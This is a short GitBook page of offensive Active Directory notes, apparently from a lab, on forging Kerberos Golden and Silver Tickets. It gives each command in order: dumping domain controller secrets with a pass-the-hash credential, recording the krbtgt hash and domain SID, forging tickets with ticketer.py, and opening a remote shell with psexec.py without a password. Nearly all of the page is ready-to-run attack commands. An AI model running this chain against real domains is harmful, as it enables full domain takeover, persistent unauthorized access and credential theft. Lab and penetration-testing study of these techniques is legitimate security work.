---
description: >-
  Active Directory security notes for Kerberos Golden Ticket and Silver Ticket,
  covering enumeration, Kerberos, credentials, ACL abuse, lateral movement,
  exploitation workflow, and validation steps.
icon: ticket
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---

# Kerberos Golden Ticket and Silver Ticket

The goal is to forge our own Kerberos tickets.

To do this, we start by retrieving the necessary secrets from the domain controller.

{% code overflow="wrap" %}
```bash
secretsdump.py administrador@172.16.0.100 -hashes :a87f3a337d73085c45f9416be5787d86 
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (13) (1).png" alt=""><figcaption></figcaption></figure>

Here we retrieve the hash of the `krbtgt` account.

* 2ebd06648a79ae82327c33648b68aa82

<figure><img src="../../.gitbook/assets/image (14) (1) (1).png" alt=""><figcaption></figcaption></figure>

We also recover the `Domain SID`.

{% code overflow="wrap" %}
```bash
Get-ADDomain
```
{% endcode %}

* S-1-5-21-3587670147-487768648-1292400310

<figure><img src="../../.gitbook/assets/image (15) (1) (1).png" alt=""><figcaption></figcaption></figure>

With `ticketer.py` we can generate a Golden Ticket for this account.

{% code overflow="wrap" %}
```bash
ticketer.py -nthash 2ebd06648a79ae82327c33648b68aa82 -domain-sid S-1-5-21-3587670147-487768648-1292400310 -domain whoami.local administrador
```
{% endcode %}

We then load this ticket into the local Kerberos cache.

{% code overflow="wrap" %}
```bash
export KRB5CCNAME=/home/jordan/administrador.ccache
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (17) (1).png" alt=""><figcaption></figcaption></figure>

Once the ticket is loaded, we can log in remotely without a password.

{% code overflow="wrap" %}
```bash
psexec.py whoami.local/administrador@DC01.whoami.local -k -no-pass
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (18) (1).png" alt=""><figcaption></figcaption></figure>

To generate a Silver Ticket, the principle remains the same, but the ticket is for a specific service.

{% code overflow="wrap" %}
```bash
ticketer.py -nthash 2ebd06648a79ae82327c33648b68aa82 -domain-sid S-1-5-21-3587670147-487768648-1292400310 -domain whoami.local -spn cifs/DC01.whoami.local administrador
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (20) (1).png" alt=""><figcaption></figcaption></figure>
